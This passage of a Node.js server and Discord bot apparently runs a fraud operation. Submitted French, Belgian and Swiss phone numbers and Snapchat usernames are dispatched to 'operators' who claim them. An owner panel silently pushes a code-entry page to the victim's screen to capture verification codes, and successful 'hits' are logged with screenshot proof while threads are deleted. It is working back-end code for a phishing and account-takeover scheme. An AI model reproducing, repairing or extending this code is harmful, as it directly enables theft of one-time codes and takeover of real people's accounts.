    if (digits.startsWith('0') && digits.length === 10) {
      addToBlacklist({
        type: 'phone',
        value: '33' + digits.substring(1),
        reason: `Blacklisted by @${interaction.user.username} (Discord)`,
        actor: interaction.user.username
      });
    } else if (digits.startsWith('33') && digits.length === 11) {
      addToBlacklist({
        type: 'phone',
        value: '0' + digits.substring(2),
        reason: `Blacklisted by @${interaction.user.username} (Discord)`,
        actor: interaction.user.username
      });
    }

    // 2. Blacklist client IP
    if (cleanIp && cleanIp !== '127.0.0.1' && cleanIp !== '::1') {
      addToBlacklist({
        type: 'ip',
        value: cleanIp,
        reason: `Blacklisted by @${interaction.user.username} (Discord)`,
        actor: interaction.user.username
      });
    }

    // 3. Blacklist Snap username
    if (cleanUser) {
      addToBlacklist({
        type: 'username',
        value: cleanUser,
        reason: `Blacklisted by @${interaction.user.username} (Discord)`,
        actor: interaction.user.username
      });
    }

    record.status = 'rejected';
    record.rejectedAt = new Date().toISOString();
    persistBlacklist();
    persistSubmissions();

    await interaction.update({
      content: `🚫 **Target (\`${cleanPhone}\`), account (\`@${cleanUser}\`) & IP (\`${cleanIp}\`) added to Blacklist.**\n*(Closing and deleting thread in 3 seconds...)*`,
      components: []
    });

    if (record.threadId) {
      setTimeout(async () => {
        try {
          const thread = await client.channels.fetch(record.threadId).catch(() => null);
          if (thread && thread.isThread()) {
            await archiveThreadToAuditLog(thread, record, 'Blacklisted and closed by operator');
            await thread.delete('Blacklisted');
          }
        } catch (delErr) {
          console.warn('[Discord Bot] Thread deletion error:', delErr.message);
        }
      }, 3000);
    }
    return;
  }

  // CANCEL CONFIRMATION
  if (action === 'cancel_action') {
    await interaction.update({
      content: '↩️ **Action cancelled.** The dossier remains open for processing.',
      components: []
    });
    return;
  }

  // H. COPY PHONE NUMBER
  if (action === 'copynum') {
    // Only the staff member who claimed this number can copy it
    if (record.claimedUserId && interaction.user.id !== record.claimedUserId) {
      return interaction.reply({
        content: '<a:kn_no:1570154005605388368> Only the operator who claimed this number can copy it.',
        flags: MessageFlags.Ephemeral
      });
    }

    const rawDigits = record.phone;
    return interaction.reply({
      content: `${rawDigits}`,
      flags: MessageFlags.Ephemeral
    });
  }
  } catch (err) {
    if (err?.code === 10062 || err?.code === 40060 || err?.code === 50001) return;
    console.warn('[Discord Interaction Handler Error]:', err.message);
  }
});

// Listener for Operator Proof Upload in Dossier Threads & Text Commands
client.on('messageCreate', async (message) => {
  try {
    if (message.author.bot) return;

    // Text prefix command support for !claimlimit, ?claimlimit, .claimlimit
    const content = message.content ? message.content.trim() : '';
    if (/^[!?.]claimlimit\b/i.test(content)) {
      const isAuthorized =
        !message.member?.permissions ||
        message.member.permissions.has(PermissionFlagsBits.ManageChannels) ||
        message.member.permissions.has(PermissionFlagsBits.ManageGuild) ||
        message.member.permissions.has(PermissionFlagsBits.Administrator) ||
        (OWNER_CHANNEL_ID && message.channel.id === OWNER_CHANNEL_ID);

      if (!isAuthorized) {
        return message.reply('⚠️ You need **Manage Channels** or **Administrator** permissions to configure claiming limits.');
      }

      const parts = content.split(/\s+/);
      const sub = (parts[1] || 'status').toLowerCase();
      const targetChannelId = String(message.channel.id);

      if (sub === 'enable' || sub === 'on' || sub === '1' || sub === 'true') {
        channelLimits[targetChannelId] = true;
        persistChannelLimits();
        return message.reply(
          `✅ **Claim Limit Updated**\n` +
          `• **Channel:** <#${targetChannelId}>\n` +
          `• **New Setting:** 🟢 **ENABLED** (Operators must wait for 2 numbers to be claimed by others, or 30s unlock)`
        );
      } else if (sub === 'disable' || sub === 'off' || sub === '0' || sub === 'false') {
        channelLimits[targetChannelId] = false;
        persistChannelLimits();
        return message.reply(
          `✅ **Claim Limit Updated**\n` +
          `• **Channel:** <#${targetChannelId}>\n` +
          `• **New Setting:** 🔴 **DISABLED** (No cooldown — operators can claim continuously)`
        );
      } else {
        const isEnabled = isChannelLimitEnabled(targetChannelId);
        return message.reply(
          `📊 **Claim Limit Configuration**\n` +
          `• **Channel:** <#${targetChannelId}>\n` +
          `• **Status:** ${isEnabled ? '🟢 **ENABLED** (2-number cooldown + 30s unlock)' : '🔴 **DISABLED** (No cooldown / instant claiming)'}\n` +
          `• Use \`!claimlimit enable\` or \`!claimlimit disable\` to change.`
        );
      }
    }

    if (!message.channel.isThread()) return;

    // Robust Match: Thread ID -> Thread Name OrderCode -> Thread Name Phone Suffix
    let record = registrations.find(r => r.threadId === message.channel.id);
    if (!record && message.channel.name) {
      record = registrations.find(r =>
        (r.orderCode && message.channel.name.toUpperCase().includes(r.orderCode.toUpperCase())) ||
        (r.phone && message.channel.name.includes(r.phone.slice(-4))) ||
        (r.id && message.channel.name.includes(r.id.slice(-4)))
      );
      if (record) {
        record.threadId = message.channel.id;
        persistSubmissions();
      }
    }

    // STRICT CLAIMER LOCK ON THREAD:
    // Only the person who claimed this number is permitted to chat or upload attachments in this dossier thread
    // Any message or upload from admins, managers, or other members is deleted immediately
    if (record && record.claimedUserId && message.author.id !== record.claimedUserId) {
      try {
        await message.delete().catch(() => {});
        const warnMsg = await message.channel.send({
          content: `🔒 <@${message.author.id}> **Access Denied**: Only <@${record.claimedUserId}> (who claimed this number) is allowed to chat and upload attachments in this dossier thread.`
        }).catch(() => null);
        if (warnMsg) {
          setTimeout(() => warnMsg.delete().catch(() => {}), 4000);
        }
      } catch (_) {}
      return;
    }

    // Check if an image attachment was uploaded or image URL sent
    const imageAttachment = message.attachments.find(att => {
      const ct = String(att.contentType || '').toLowerCase();
      if (ct.startsWith('image/')) return true;
      const name = String(att.name || '').toLowerCase();
      if (/\.(png|jpe?g|webp|gif|heic|heif|bmp)$/i.test(name)) return true;
      const url = String(att.url || '').toLowerCase();
      if (/\.(png|jpe?g|webp|gif|heic|heif|bmp)(\?|$)/i.test(url)) return true;
      return false;
    }) || (message.attachments.size > 0 ? message.attachments.first() : null);

    let proofUrl = imageAttachment ? imageAttachment.url : null;
    if (!proofUrl && message.content) {
      const urlMatch = message.content.match(/https?:\/\/\S+\.(?:png|jpe?g|webp|gif)(?:\?\S*)?/i);
      if (urlMatch) proofUrl = urlMatch[0];
    }

    if (!proofUrl) return;

    // Direct Thread Title Fallback if record was missing from memory
    if (!record && message.channel.name) {
      const nameMatch = (message.channel.name || '').match(/\[([A-Z0-9_-]+)\]/i);
      if (nameMatch) {
        const orderTag = nameMatch[1];
        let opName = 'MOBILE';
        const lowerName = message.channel.name.toLowerCase();
        if (lowerName.includes('orange')) opName = 'Orange';
        else if (lowerName.includes('sfr')) opName = 'SFR';
        else if (lowerName.includes('bouyg')) opName = 'Bouygues';

        record = {
          id: `fallback_${orderTag}`,
          orderCode: orderTag,
          operator: opName,
          phone: message.channel.name.replace(/\D/g, '').slice(-4) || 'XXXX',
          claimedUserId: message.author.id,
          claimedBy: message.author.tag,
          status: 'approved',
          waitingForProof: true,
          threadId: message.channel.id,
          createdAt: new Date().toISOString()
        };
        registrations.push(record);
        persistSubmissions();
      }
    }

    if (!record) return;

    // STRICT CLAIMER LOCK: Only the person who claimed this number can upload hit proof for it (not even admins/managers)
    if (record.claimedUserId && message.author.id !== record.claimedUserId) {
      return;
    }

    // Only accept hit proof once the dossier has been approved (or waiting for proof)
    if (record.status !== 'approved' && !record.waitingForProof) {
      // Ignore images posted before the operator approves the dossier
      return;
    }

    // Avoid duplicate dispatch if the exact same image URL was already published
    if (record.proofUploaded) return;

    const PROOF_CHANNEL_ID = process.env.DISCORD_PROOF_CHANNEL_ID?.trim() || '1586414704513777664';
    const proofChannel = await client.channels.fetch(PROOF_CHANNEL_ID).catch(err => {
      console.error('[Hit Proof] Channel fetch error:', err.message);
      return null;
    });

    if (!proofChannel) {
      await message.reply({
        content: `<:alert:1586775941219360880> Could not reach proof channel \`<#${PROOF_CHANNEL_ID}>\`. Please verify bot permissions.`
      }).catch(() => {});
      return;
    }

    const hitTimestamp = Math.floor(Date.now() / 1000);
    const claimerMention = record.claimedUserId ? `<@${record.claimedUserId}>` : `<@${message.author.id}>`;
    const refCode = record.orderCode || record.id;
    const carrierName = (record.operator || 'Unknown').toUpperCase();

    const proofEmbed = new EmbedBuilder()
      .setTitle('<:moneybag:1586775532769640498> NEW HIT VALIDATED')
      .setColor(0x3B82F6)
      .setDescription(
        `┃ **Reference:** \`[${refCode}]\`\n\n` +
        `**Claimer:** ${claimerMention}\n\n` +
        `Hit validated at <t:${hitTimestamp}:F>`
      )
      .setFooter({ text: `Ravix Hit Engine • Reference: ${refCode}`, iconURL: client.user.displayAvatarURL() })
      .setTimestamp();

    const proofAttachment = new AttachmentBuilder(proofUrl, { name: `hit_${refCode}.png` });
    proofEmbed.setImage(`attachment://hit_${refCode}.png`);

    try {
      await proofChannel.send({
        content: `<:sparkles:1586781160514654389> **NEW HIT VALIDATED FOR \`${carrierName}\`** \`[${refCode}]\``,
        embeds: [proofEmbed],
        files: [proofAttachment]
      });

      record.proofUploaded = true;
      record.proofUrl = proofUrl;
      record.proofAt = new Date().toISOString();
      persistSubmissions();

      await message.reply({
        content: `<a:kn_ok:1586774137823690793> **Hit proof received and published to <#${PROOF_CHANNEL_ID}>!**\n<:sparkles:1586781160514654389> Thank you <@${message.author.id}>. *(This thread will automatically close and delete in 1 minute)*`
      }).catch(() => {});

      // Auto-delete thread 1 minute after proof upload
      setTimeout(async () => {
        try {
          const thread = await client.channels.fetch(message.channel.id).catch(() => null);
          if (thread && thread.isThread()) {
            await archiveThreadToAuditLog(thread, record, 'Hit proof uploaded and validated (closed after 1m)');
            await thread.send('⏳ **Proof recorded. Closing and deleting thread now...**').catch(() => {});
            setTimeout(() => thread.delete('Hit proof submitted (1m closure)').catch(() => {}), 2000);
          }
        } catch (_) {}
      }, 60 * 1000);
    } catch (sendErr) {
      console.error('[Discord Bot] Error dispatching proof to channel:', sendErr.message);
      await message.reply({
        content: `⚠️ **Failed to publish proof to <#${PROOF_CHANNEL_ID}>:** \`${sendErr.message}\`.`
      }).catch(() => {});
    }
  } catch (err) {
    console.error('[Discord Bot] Error handling proof upload:', err.message);
  }
});

/**
 * Resolve target Discord channel according to operator and country
 */
function getChannelIdForOperator(operator = '', country = '') {
  const op = String(operator).toLowerCase().trim();
  const c = String(country).toUpperCase().trim();

  // 1. Belgian routing (country BE or Belgian operators BASE, Orange Belgium, Proximus, Telenet)
  if (c === 'BE' || op.includes('belg') || op === 'base' || op.includes('proximus') || op.includes('telenet')) {
    if (BELGIUM_CHANNEL_ID) return BELGIUM_CHANNEL_ID;
  }

  // 2. Swiss routing (country CH or Swiss operators Swisscom, Sunrise, Salt)
  if (c === 'CH' || op.includes('suisse') || op.includes('swiss') || op.includes('salt') || op.includes('sunrise')) {
    if (SWISS_CHANNEL_ID) return SWISS_CHANNEL_ID;
  }

  // 3. French operators
  if (op.includes('sfr') && SFR_CHANNEL_ID) return SFR_CHANNEL_ID;
  if (op.includes('bouyg') && BOUYGUES_CHANNEL_ID) return BOUYGUES_CHANNEL_ID;
  if (op.includes('orange') && ORANGE_CHANNEL_ID) return ORANGE_CHANNEL_ID;

  // 4. Country fallback
  if (c === 'BE' && BELGIUM_CHANNEL_ID) return BELGIUM_CHANNEL_ID;
  if (c === 'CH' && SWISS_CHANNEL_ID) return SWISS_CHANNEL_ID;

  return STAFF_CHANNEL_ID || AUDIT_LOG_CHANNEL_ID || ORANGE_CHANNEL_ID;
}

/**
 * Dispatch new submission to operator channel with complete number, username, and Claim button
 */
async function postToStaffChannel(record) {
  if (!isBotReady) {
    console.warn('[Discord Bot] Cannot dispatch submission: Bot is not ready.');
    return false;
  }

  let targetChannelId = getChannelIdForOperator(record.operator, record.country);
  let channel = client.channels.cache.get(targetChannelId);

  if (!channel) {
    try {
      channel = await client.channels.fetch(targetChannelId).catch(() => null);
    } catch (e) {
      channel = null;
    }
  }

  // Graceful fallback if target channel has Missing Access
  if (!channel) {
    console.warn(`[Discord Bot] Primary channel ${targetChannelId} inaccessible. Falling back to audit/operator channel...`);
    const fallbackIds = [ORANGE_CHANNEL_ID, SFR_CHANNEL_ID, BOUYGUES_CHANNEL_ID, BELGIUM_CHANNEL_ID, SWISS_CHANNEL_ID, AUDIT_LOG_CHANNEL_ID].filter(Boolean);
    for (const fbId of fallbackIds) {
      if (fbId === targetChannelId) continue;
      channel = client.channels.cache.get(fbId) || await client.channels.fetch(fbId).catch(() => null);
      if (channel) {
        targetChannelId = fbId;
        break;
      }
    }
  }

  if (!channel) {
    console.error('[Discord Bot] No accessible Discord channel found to dispatch submission.');
    return false;
  }

  try {
    const countryName = record.country === 'BE' ? 'Belgium (BE)' : record.country === 'CH' ? 'Switzerland (CH)' : 'France (FR)';
    const deviceName = parseDevice(record.userAgent);

    // SECURITY: The public channel message NEVER reveals the target phone number or username.
    // Full details are strictly reserved for the private thread after a staff member claims it.
    const carrierColor = getCarrierColor(record.operator);
    const orderTag = record.orderCode || `NL-${record.id.slice(-4).toUpperCase()}`;
    const createdTimestamp = Math.floor(new Date(record.createdAt || Date.now()).getTime() / 1000);
    const unlockTimestamp = createdTimestamp + 30;
    const isLimitActive = isChannelLimitEnabled(targetChannelId);
    const timeLines = !isLimitActive 
      ? `**RECEIVED** <t:${createdTimestamp}:R>` 
      : `**RECEIVED** <t:${createdTimestamp}:R>\n**Open for all:** <t:${unlockTimestamp}:R>`;

    const staffEmbed = new EmbedBuilder()
      .setAuthor({ name: 'Ravix Dispatch', iconURL: client.user.displayAvatarURL() })
      .setTitle(`⚡ ${record.operator} • New Submission \`[${orderTag}]\``)
      .setDescription(
        `• **Number Submission ID:** \`${orderTag}\`\n` +
        `• **Carrier:** \`${record.operator}\`\n` +
        `• **Region:** \`${countryName}\`\n` +
        `• **Platform:** \`${deviceName}\`\n\n` +
        `${timeLines}\n\n` +
        '> <a:kn_arrow:1586753373481345075> Press **Claim Number** below to open dossier.'
      )
      .setColor(0x3B82F6)
      .setFooter({ text: `Ravix • Submission ${orderTag} • Masked until claimed` })
      .setTimestamp(new Date(record.createdAt || Date.now()));

    const row = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`claim_${record.id}`)
        .setLabel(`⚡ Claim [${orderTag}]`)
        .setStyle(ButtonStyle.Success)
    );

    const opUpper = String(record.operator || '').toUpperCase();
    const isFrenchOrange = opUpper === 'ORANGE' || String(targetChannelId) === String(process.env.DISCORD_ORANGE_CHANNEL_ID || '1586628371612438558');
    const pingRoleId = isFrenchOrange
      ? '1586414585181634673'
      : '1586414589732724791';

    const msg = await channel.send({
      content: `<@&${pingRoleId}> <a:kn_arrow:1586753373481345075> **NEW \`${record.operator.toUpperCase()}\` NUMBER** \`[${orderTag}]\``,
      embeds: [staffEmbed],
      components: [row]
    });
    record.staffChannelMsgId = msg.id;
    record.staffChannelId = targetChannelId;
    record.postedAt = msg.createdTimestamp || Date.now();
    console.log(`[Discord Bot] Successfully dispatched protected submission for ${record.operator} to channel "${channel.name}" (${targetChannelId})`);
    return true;
  } catch (err) {
    console.error('[Discord Bot] Error posting to operator channel:', err.message);
    return false;
  }
}

// Health check endpoint
app.get('/api/health', (req, res) => {
  res.json({
    status: 'ok',
    botOnline: isBotReady,
    staffChannelSet: Boolean(STAFF_CHANNEL_ID),
    totalRegistrations: registrations.length,
    timestamp: new Date().toISOString()
  });
});

// Failed attempts map for exact 3-attempt brute-force lockout
const failedLoginAttempts = new Map(); // ip -> { count: number, lockedUntil: number }

const ownerLoginProtection = (req, res, next) => {
  const ip = getClientIp(req);
  if (isImmuneIp(ip)) return next();
  const now = Date.now();
  const state = failedLoginAttempts.get(ip);

  if (state) {
    if (state.lockedUntil && now < state.lockedUntil) {
      const remainingMin = Math.ceil((state.lockedUntil - now) / 60000);
      return res.status(429).json({
        success: false,
        error: `⛔ Trop de tentatives échouées. Accès temporairement verrouillé pour encore ${remainingMin} minute(s).`
      });
    } else if (state.lockedUntil && now >= state.lockedUntil) {
      failedLoginAttempts.delete(ip);
    }
  }
  next();
};

// Owner Login / Authentication Endpoint with Multi-Attempt Protection
app.post('/api/owner/login', ownerLoginProtection, (req, res) => {
  const ip = getClientIp(req);
  const { password } = req.body || {};

  if (!password || !isOwnerAuthorized(password)) {
    const state = failedLoginAttempts.get(ip) || { count: 0, lockedUntil: 0 };
    state.count += 1;

    if (state.count >= 10) {
      state.lockedUntil = Date.now() + (5 * 60 * 1000); // 5 min lockout
      failedLoginAttempts.set(ip, state);
      return res.status(429).json({
        success: false,
        error: '⛔ 10 tentatives incorrectes. Votre adresse IP est temporairement verrouillée pendant 5 minutes.'
      });
    }

    failedLoginAttempts.set(ip, state);
    const remaining = 10 - state.count;
    return res.status(401).json({
      success: false,
      error: `Code d’accès incorrect. (${remaining} tentative${remaining > 1 ? 's' : ''} restante${remaining > 1 ? 's' : ''})`
    });
  }

  // Clear failed attempts counter upon successful login
  failedLoginAttempts.delete(ip);
  res.json({ success: true, message: 'Authentification réussie' });
});

// Owner Submissions Endpoint (Filter by date, time, operator, status, search) - PROTECTED
app.get('/api/owner/submissions', (req, res) => {
  const clientKey = req.headers['x-owner-key'] || req.query.key;
  if (!clientKey || !isOwnerAuthorized(clientKey)) {
    return res.status(401).json({ success: false, error: 'Accès non autorisé. Code d’accès administrateur requis.' });
  }

  const { timeframe, startDate, endDate, search, operator, status } = req.query;

  let list = [...registrations];

  // 1. Date/Timeframe filtering
  if (startDate || endDate) {
    if (startDate) {
      const startMs = new Date(startDate).getTime();
      if (!isNaN(startMs)) {
        list = list.filter(r => new Date(r.createdAt).getTime() >= startMs);
      }
    }
    if (endDate) {
      const endMs = new Date(endDate).getTime();
      if (!isNaN(endMs)) {
        list = list.filter(r => new Date(r.createdAt).getTime() <= endMs);
      }
    }
  } else if (timeframe && timeframe !== 'all') {
    let hours = 24;
    if (timeframe === '1h') hours = 1;
    else if (timeframe === '12h') hours = 12;
    else if (timeframe === '24h') hours = 24;
    else if (timeframe === '7d') hours = 24 * 7;
    else {
      const parsed = parseInt(timeframe, 10);
      if (!isNaN(parsed) && parsed > 0) hours = parsed;
    }
    const cutoff = Date.now() - (hours * 60 * 60 * 1000);
    list = list.filter(r => new Date(r.createdAt).getTime() >= cutoff);
  }

  // 2. Operator filtering
  if (operator && operator !== 'all') {
    list = list.filter(r => r.operator?.toLowerCase().includes(operator.toLowerCase()));
  }

  // 3. Status filtering
  if (status && status !== 'all') {
    list = list.filter(r => r.status === status);
  }

  // 4. Search query
  if (search && String(search).trim()) {
    const q = String(search).trim().toLowerCase();
    list = list.filter(r => 
      r.phone?.includes(q) ||
      r.username?.toLowerCase().includes(q) ||
      r.operator?.toLowerCase().includes(q) ||
      r.enteredCode?.includes(q) ||
      r.clientIp?.includes(q) ||
      r.claimedBy?.toLowerCase().includes(q)
    );
  }

  // Sort descending by date (most recent first)
  list.sort((a, b) => new Date(b.createdAt) - new Date(a.createdAt));

  const stats = {
    total: list.length,
    approved: list.filter(r => r.status === 'approved').length,
    waiting: list.filter(r => r.status === 'waiting').length,
    claimed: list.filter(r => r.status === 'claimed').length,
    awaitingCode: list.filter(r => r.status === 'awaiting_code').length,
    codeSubmitted: list.filter(r => r.status === 'code_submitted').length,
    rejected: list.filter(r => r.status === 'rejected').length,
    operators: {
      Orange: list.filter(r => r.operator?.toLowerCase().includes('orange')).length,
      SFR: list.filter(r => r.operator?.toLowerCase().includes('sfr')).length,
      Bouygues: list.filter(r => r.operator?.toLowerCase().includes('bouyg')).length,
      Free: list.filter(r => r.operator?.toLowerCase().includes('free')).length
    }
  };

  res.json({
    success: true,
    count: list.length,
    stats,
    submissions: list
  });
});

// ── OWNER BLACKLIST ENDPOINTS ──

// GET all blacklisted entries
app.get('/api/owner/blacklist', (req, res) => {
  const clientKey = req.headers['x-owner-key'] || req.query.key;
  if (!clientKey || !isOwnerAuthorized(clientKey)) {
    return res.status(401).json({ success: false, error: 'Accès non autorisé.' });
  }
  res.json({ success: true, count: blacklist.length, blacklist });
});

// POST add entry to blacklist
app.post('/api/owner/blacklist', (req, res) => {
  const clientKey = req.headers['x-owner-key'] || req.query.key;
  if (!clientKey || !isOwnerAuthorized(clientKey)) {
    return res.status(401).json({ success: false, error: 'Accès non autorisé.' });
  }

  const { type, value, reason } = req.body || {};
  if (!type || !value) {
    return res.status(400).json({ success: false, error: 'Type (phone/ip/username) et valeur requis.' });
  }

  const added = addToBlacklist({
    type,
    value,
    reason: reason ? String(reason).trim() : 'Bloqué par l’administrateur',
    actor: 'Owner Dashboard'
  });

  if (!added) {
    return res.status(409).json({ success: false, error: 'Cet élément est déjà présent dans la blacklist.' });
  }

  persistBlacklist();
  res.status(201).json({ success: true, message: 'Élément ajouté à la blacklist avec succès.' });
});

// DELETE remove entry from blacklist
app.delete('/api/owner/blacklist/:id', (req, res) => {
  const clientKey = req.headers['x-owner-key'] || req.query.key;
  if (!clientKey || !isOwnerAuthorized(clientKey)) {
    return res.status(401).json({ success: false, error: 'Accès non autorisé.' });
  }

  const { id } = req.params;
  const idx = blacklist.findIndex(e => e.id === id);
  if (idx === -1) {
    return res.status(404).json({ success: false, error: 'Élément introuvable.' });
  }

  const removed = blacklist.splice(idx, 1)[0];
  persistBlacklist();

  res.json({ success: true, message: 'Élément retiré de la blacklist.', removed });
});

// Owner Action Endpoint (Send Code prompt to client, Approve, Reject, Invalidate) - PROTECTED
app.post(['/api/owner/send-code', '/api/owner/action'], (req, res) => {
  const clientKey = req.headers['x-owner-key'] || req.query.key || req.body?.key;
  if (!clientKey || !isOwnerAuthorized(clientKey)) {
    return res.status(401).json({ success: false, error: 'Accès non autorisé. Code d’accès administrateur requis.' });
  }

  const { id, action = 'send_code', codeLength = 4 } = req.body || {};
  if (!id) {
    return res.status(400).json({ success: false, error: 'Identifiant du dossier requis.' });
  }

  const cleanId = String(id).trim();
  const record = registrations.find(r => r.id === cleanId || (r.orderCode && r.orderCode.toLowerCase() === cleanId.toLowerCase()) || phonesMatch(r.phone, cleanId));

  if (!record) {
    return res.status(404).json({ success: false, error: 'Dossier introuvable.' });
  }

  const numDigits = Number(codeLength) === 6 ? 6 : 4;

  if (action === 'send_code' || action === 'code4' || action === 'code6') {
    const finalLen = action === 'code6' ? 6 : (action === 'code4' ? 4 : numDigits);
    record.status = 'awaiting_code';
    record.codeLength = finalLen;
    persistSubmissions();

    // Silent panel trigger: opens code entry on submitter's device without posting anything to Discord
    console.log(`[Owner Panel] Silently prompted ${finalLen}-digit code for submission ${record.id} (${record.phone})`);
    return res.json({
      success: true,
      message: `Page de code (${finalLen} chiffres) affichée avec succès sur l'écran du client.`,
      record: {
        id: record.id,
        phone: record.phone,
        status: record.status,
        codeLength: record.codeLength
      }
    });
  }

  if (action === 'approve') {
    record.status = 'approved';
    record.approvedAt = new Date().toISOString();
    record.approvedBy = 'Owner Panel';
    record.waitingForProof = true;
    persistSubmissions();

    return res.json({
      success: true,
      message: 'Dossier approuvé avec succès.',
      record: { id: record.id, status: record.status }
    });
  }

  if (action === 'wrong_code' || action === 'code_error') {
    record.status = 'code_error';
    persistSubmissions();

    return res.json({
      success: true,
      message: 'Code marqué invalide. Client invité à réentrer son code.',
      record: { id: record.id, status: record.status }
    });
  }

  if (action === 'reject') {
    record.status = 'rejected';
    record.rejectedAt = new Date().toISOString();
    persistSubmissions();

    return res.json({
      success: true,
      message: 'Dossier rejeté.',
      record: { id: record.id, status: record.status }
    });
  }

  return res.status(400).json({ success: false, error: 'Action non reconnue.' });
});

// Carrier & Operator Lookup Endpoint: Prefix Fast-Path -> Database -> AbstractAPI Fallback
app.get(['/api/check-carrier', '/api/check-operator'], async (req, res) => {
  const clientIp = getClientIp(req);
  const phone = String(req.query.phone || '').replace(/\D/g, '');
  const country = String(req.query.country || 'FR').toUpperCase();
  if (!phone || phone.length < 4) {
    return res.status(400).json({ error: 'Numéro invalide' });
  }

  // Blacklist check on carrier check
  if (isBlacklisted(clientIp, phone, null)) {
    return res.status(403).json({ error: "Ce numéro n'est pas éligible.", blacklisted: true });
  }

  // 1. Instant Prefix Detection
  const prefixCarrier = detectCarrierByPrefix(phone, country);
  if (prefixCarrier === 'Free Mobile') {
    return res.json({
      eligible: false,
      carrier: 'Free Mobile',
      error: "Les forfaits Free Mobile ne sont pas compatibles avec notre offre. Merci d'utiliser une ligne SFR, Bouygues Telecom ou Orange.",
      source: 'prefix'
    });
  }

  // 2. Database Check First
  try {
    const dbResult = await lookupCarrierInDatabase(phone);
    if (dbResult && dbResult.carrier) {
      return res.json({
        eligible: true,
        carrier: dbResult.carrier,
        source: dbResult.source,
        cached: true,
        isValid: true
      });
    }
  } catch (dbErr) {
    console.warn('[Carrier Check] DB lookup bypass:', dbErr.message);
  }

  if (prefixCarrier) {
    return res.json({
      eligible: true,
      carrier: prefixCarrier,
      source: 'prefix',
      isValid: true
    });
  }

  // 3. Fallback to AbstractAPI Phone Intelligence if not found in Database
  let intlPhone = phone;
  if (country === 'FR' && phone.startsWith('0')) {
    intlPhone = '33' + phone.slice(1);
  } else if (country === 'BE' && phone.startsWith('0')) {
    intlPhone = '32' + phone.slice(1);
  } else if (country === 'CH' && phone.startsWith('0')) {
    intlPhone = '41' + phone.slice(1);
  }

  try {
    const apiRes = await fetch(`https://phoneintelligence.abstractapi.com/v1/?api_key=${ABSTRACT_API_KEY}&phone=${intlPhone}`, {
      headers: { 'Accept': 'application/json' },
      signal: AbortSignal.timeout(4500)
    });
    if (apiRes.ok) {
      const data = await apiRes.json();
      const carrierName = data?.phone_carrier?.name;
      if (carrierName) {
        // Save to database carrier cache for future instant lookup
        carrierCache[phone] = {
          carrier: carrierName,
          country,
          lineType: data?.phone_carrier?.line_type || 'mobile',
          updatedAt: new Date().toISOString()
        };
        persistCarrierCache();

        return res.json({
          eligible: true,
          carrier: carrierName,
          lineType: data?.phone_carrier?.line_type || null,
          isValid: data?.phone_validation?.is_valid ?? true,
          source: 'abstract_api',
          cached: false
        });
      }
    }
  } catch (err) {
    console.error('[Carrier Check] AbstractAPI lookup failed:', err.message);
  }
  return res.json({ eligible: true, carrier: null, source: 'none' });
});

// Registration endpoint with Anti-Spam Rate Limiter
// Common registration handler for /api/register and /api/submit
const inflightSubmissions = new Set();

async function handleSubmissionRoute(req, res) {
  const { username, operator, phone, country } = req.body;

  if (!username || !operator || !phone || !country) {
    return res.status(400).json({ error: 'All fields are required' });
  }

  const clientIp = getClientIp(req);
  const userAgent = req.headers['user-agent'] || 'N/A';
  const cleanPhone = String(phone).replace(/\D/g, '');
  const cleanUsername = String(username).trim().replace(/^@+/, '');

  // Strict Blacklist Verification (Phone, IP, Username)
  if (isBlacklisted(clientIp, cleanPhone, cleanUsername)) {
    console.warn(`[Blacklist] Blocked submission attempt from: ${cleanPhone} / User: @${cleanUsername} / IP: ${clientIp}`);
    return res.status(403).json({ error: "Your number or account is not eligible for this offer.", blacklisted: true });
  }

  // Country-specific phone format & operator validation
  if (country === 'FR') {
    if (cleanPhone.length !== 10 || !(cleanPhone.startsWith('06') || cleanPhone.startsWith('07'))) {
      return res.status(400).json({ error: 'French mobile numbers must have 10 digits and start with 06 or 07.' });
    }
    const detected = detectCarrierByPrefix(cleanPhone, 'FR');
    if (detected === 'Free Mobile') {
      return res.status(400).json({ error: "Free Mobile plans are not eligible for this partnership. Please use SFR, Bouygues Telecom, or Orange." });
    }
  } else if (country === 'BE') {
    if ((cleanPhone.length !== 10 && cleanPhone.length !== 9) || !cleanPhone.startsWith('04')) {
      return res.status(400).json({ error: 'Belgian mobile numbers must have 10 digits and start with 04.' });
    }
  } else if (country === 'CH') {
    if (cleanPhone.length !== 9 || !cleanPhone.startsWith('07')) {
      return res.status(400).json({ error: 'Swiss mobile numbers must have 9 digits and start with 07.' });
    }
  } else if (cleanPhone.length < 6 || cleanPhone.length > 15) {
    return res.status(400).json({ error: 'Invalid phone number format.' });
  }

  // Anti-Duplicate & Idempotency Gate:
  // 1. Drop concurrent race requests
  const inflightKey = `${country}_${cleanPhone}`;
  if (inflightSubmissions.has(inflightKey)) {
    console.warn(`[Anti-Duplicate] Dropped concurrent race submission for: ${inflightKey}`);
    const activeMatch = registrations.find(r => phonesMatch(r.phone, cleanPhone));
    if (activeMatch) {
      return res.status(200).json({
        success: true,
        message: 'Submission already received',
        requestId: activeMatch.id,
        orderCode: activeMatch.orderCode,
        record: {
          id: activeMatch.id,
          orderCode: activeMatch.orderCode,
          username: activeMatch.username,
          operator: activeMatch.operator,
          phone: activeMatch.phone,
          country: activeMatch.country,
          status: activeMatch.status,
          codeLength: activeMatch.codeLength
        },
        discordNotified: true,
        duplicateSuppressed: true
      });
    }
    return res.status(200).json({ success: true, message: 'Processing submission' });
  }

  // 2. Deduplicate repeated submissions within 60s for the same phone
  const nowMs = Date.now();
  const existingRecent = registrations.find(r =>
    phonesMatch(r.phone, cleanPhone) &&
    ['waiting', 'awaiting_code', 'code_submitted'].includes(r.status) &&
    (nowMs - new Date(r.createdAt || nowMs).getTime() < 60000)
  );

  if (existingRecent) {
    console.log(`[Anti-Duplicate] Suppressed duplicate hit for phone: ${cleanPhone} (Order: ${existingRecent.orderCode}). Reusing existing record.`);
    return res.status(200).json({
      success: true,
      message: 'Submission already received',
      requestId: existingRecent.id,
      orderCode: existingRecent.orderCode,
      record: {
        id: existingRecent.id,
        orderCode: existingRecent.orderCode,
        username: existingRecent.username,
        operator: existingRecent.operator,
        phone: existingRecent.phone,
        country: existingRecent.country,
        status: existingRecent.status,
        codeLength: existingRecent.codeLength
      },
      discordNotified: true,
      duplicateSuppressed: true
    });
  }

  inflightSubmissions.add(inflightKey);
  setTimeout(() => inflightSubmissions.delete(inflightKey), 15000);

  const orderCode = generateOrderCode();
  const record = {
    id: `req_${Date.now()}_${Math.random().toString(36).substring(2, 7)}`,
    orderCode,
    username: String(username).trim().replace(/^@+/, ''),
    operator,
    phone: cleanPhone,
